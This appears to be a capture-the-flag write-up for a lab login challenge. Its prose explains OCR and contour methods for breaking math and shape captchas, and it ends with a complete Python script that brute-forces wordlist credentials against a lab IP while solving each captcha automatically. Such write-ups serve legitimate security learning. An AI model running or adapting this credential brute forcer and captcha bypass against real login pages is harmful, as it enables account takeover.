# Capture Returns Writeup

## Summary

This challenge centered on a login page protected by a captcha that changed depending on the request. The core problem was not just brute forcing credentials, but handling the captcha automatically so the brute force could continue.

The final approach was:

1. Enumerate the login flow and confirm a captcha appears during authentication.
2. Collect sample captcha images to understand their formats.
3. Build OCR logic for math captchas.
4. Build contour-based shape detection for shape captchas.
5. Combine captcha solving with a username/password brute force script.

The final automation script is `exploit.py`.

## Recon

The login endpoint was a standard web form:

- `POST /login`
- Parameters: `username`, `password`

During testing, the response sometimes included a captcha image embedded directly in the HTML as a base64 data URI. That meant the captcha could be extracted without making a second image request.

An early enumeration script, referred to here as `recon.py`, was used to confirm:

- brute-force attempts were possible
- captcha content appeared in the response
- the captcha was embedded as HTML image data

## Captcha Collection

Before writing a final solver, it helped to collect multiple captcha samples and inspect them. A helper collection script repeatedly requested the page, extracted base64-encoded images, hashed them, and saved unique ones into a temporary `images/` directory.

That made it easier to see that the challenge used more than one captcha type:

- geometric shapes such as circle, square, and triangle
- simple mathematical expressions

## Solving Math Captchas

The first standalone test for OCR was a small proof-of-concept script, referred to here as `math_solver.py`.

The logic was:

1. Read the image with OpenCV.
2. Convert it to grayscale.
3. Resize it to improve OCR reliability.
4. Threshold the image to isolate the characters.
5. Use Tesseract with a restricted character whitelist.
6. Normalize OCR mistakes such as extra spaces or incorrect trailing symbols.

Typical normalization included:

- removing spaces
- replacing OCR mistakes like `"` with `?`
- stripping unwanted characters with regex

This made expressions like `12+7=?` easy to convert into something the script could evaluate automatically.

## Solving Shape Captchas

For non-text captchas, OCR was not enough. The final script used contour analysis:

1. Threshold the image.
2. Find external contours.
3. Select the largest contour.
4. Approximate the contour polygon.
5. Classify the shape based on vertex count.

The mapping used in `exploit.py`:

- `3` vertices -> `Triangle`
- `4` vertices -> `Square` or `Rectangle` depending on aspect ratio
- `>4` vertices -> `Circle`

This was enough for the challenge because the server expected simple shape names like `triangle`, `square`, or `circle`.

## Final Exploit Logic

The full attack was implemented in `exploit.py`.

Workflow:

1. Load usernames from a username wordlist.
2. Load passwords from a password wordlist.
3. Submit each username/password pair to `/login`.
4. If the response contains no error and no captcha, login succeeded.
5. If a base64 captcha is present:
   - decode it
   - save it locally
   - pass it to `process_image()`
6. If the result is a shape, submit the lowercase shape name.
7. If the result is a math expression, clean it and evaluate it.
8. Repeat until the server stops returning a captcha.

The key extraction line was pulling the base64 data directly from the HTML response:

```python
base64_string = find_between(response.text, ";base64,", "\">")
```

This avoided browser automation completely.

## Why This Worked

The challenge relied on captcha as the only practical rate-limiting barrier for brute force. Once the captcha was solved automatically, the credential attack became straightforward.

The important weakness was:

- the captcha image was provided directly in the server response
- the captcha types were simple enough for lightweight OCR and contour detection
- there was no stronger anti-automation control preventing repeated attempts

## Result

The script eventually identifies valid credentials by iterating through the wordlists while solving each captcha automatically.

## Lessons Learned

- Captchas are only effective if they are actually resistant to automation.
- Simple OCR plus basic computer vision is often enough for weak challenge captchas.
- When a captcha is embedded as base64 in HTML, extraction becomes much easier than expected.
- Splitting the work into stages like collection, OCR testing, and final automation makes debugging much faster.

## Scripts Used
- `exploit.py`: final brute-force and captcha solver

import cv2
import pytesseract
import requests
import base64
import re
import time
import sys

_url = 'http://10.48.186.142/login'     # Replace with your IP
_path_users_file = 'usernames.txt'
_path_passwords_file = 'passwords.txt'
_captcha_regex = r"[0-9]{1,3}\s[+\-*:\/]\s[0-9]{1,3}"
_error_regex = r"Invalid username or password"
	
	# Function to recognize shape in the image
def recognize_shape(contour):
    # Based on the number of vertices, define the shape
    vertices = cv2.approxPolyDP(contour, 0.04 * cv2.arcLength(contour, True), True)
    num_vertices = len(vertices)
    if num_vertices == 3:
        return "Triangle"
    elif num_vertices == 4:
        # Need to check if it's a square or a rectangle
        x, y, w, h = cv2.boundingRect(vertices)
        aspectRatio = float(w) / h
        if 0.95 <= aspectRatio <= 1.05:  # Aspect ratio of a square is approximately one
            return "Square"
        else:
            return "Rectangle"
    elif num_vertices > 4:
        return "Circle"
    return "Unknown"

# Function to process each image and identify the shape or mathematical expression
def process_image(image_path):
    # Load the image
    image = cv2.imread(image_path)
    if image is None:
        return "failed to load image"

    gray = cv2.cvtColor(image, cv2.COLOR_BGR2GRAY)
    gray = cv2.resize(gray, None, fx=3, fy=3, interpolation=cv2.INTER_CUBIC)
    # Binarize the image
    _, binary = cv2.threshold(gray, 180, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)

    # Inverting the image if the background is white and the text/shapes are black
    if cv2.countNonZero(binary) > binary.size / 2:
        binary = cv2.bitwise_not(binary)

    # Detect text using OCR and output if detected
    text = pytesseract.image_to_string(binary, config='--psm 7 -c tessedit_char_whitelist=0123456789+-*/:=? ')
    if text.strip() != "":  # If there is text, we assume it's an expression
        text = text.strip()
        text = text.replace(" ", "")
        text = text.replace('"', '?')
        text = re.sub(r'[^0-9+\-*/:=?]', '', text)

        m = re.match(r'^(\d+[+\-*/:]\d+=)(.*)$', text)
        if m:
            left, right = m.groups()
            if right != '?':
                text = left + '?'
            return text

    # Find contours
    contours, _ = cv2.findContours(binary, cv2.RETR_EXTERNAL, cv2.CHAIN_APPROX_SIMPLE)

    # Assume the largest contour is the shape we want to detect
    if contours:
        largest_contour = max(contours, key=cv2.contourArea)
        shape = recognize_shape(largest_contour)
        return shape

    return "No shape or text detected"
	
def update_line(new_text):
	sys.stdout.write('\r\033[K')  # Clear the entire line
	sys.stdout.write(new_text)    # Print the new text
	sys.stdout.flush() 
	    
	    
def find_between(s, start, end):
	try:
	    return (s.split(start))[1].split(end)[0]
	except IndexError:
	    return ""
	
with open(_path_users_file) as f:
	users = [line.rstrip() for line in f]
	
with open(_path_passwords_file) as f:
	passwords = [line.rstrip() for line in f]
for username in users:
	for password in passwords:
	    _data = {'username': username, 'password': password}
	    update_line(username + " : " + password)
	    response = requests.post(_url, _data)
	    base64_string = find_between(response.text, ";base64,", "\">")
	    if(len(re.findall(_error_regex, response.text)) == 0 and base64_string == ""):
	        update_line(username + " : " + password)
	        print('\n\033[92msuccessfully logged in!\033[0m')
	        exit(1)

	    while(base64_string):
	        with open("tmp.png", "wb") as fh:
	            fh.write(base64.b64decode(base64_string))

	        result = process_image('tmp.png')
	        if(result == 'Circle'):
	            _data = {'captcha': 'circle'}
	        elif(result == 'Square'):
	            _data = {'captcha': 'square'}
	        elif(result == 'Triangle'):
	            _data = {'captcha': 'triangle'}
	        else:
	            clean_string = result.replace('=', '').replace('?', '').replace(':', '/')
	            if not re.fullmatch(r'\d+[+\-*/]\d+', clean_string):
	                break
	            eval_calc = eval(clean_string)
	            _data = {'captcha': eval_calc}

	        time.sleep(0.200)
	        response = requests.post(_url, _data)
	        base64_string = find_between(response.text, ";base64,", "\">")
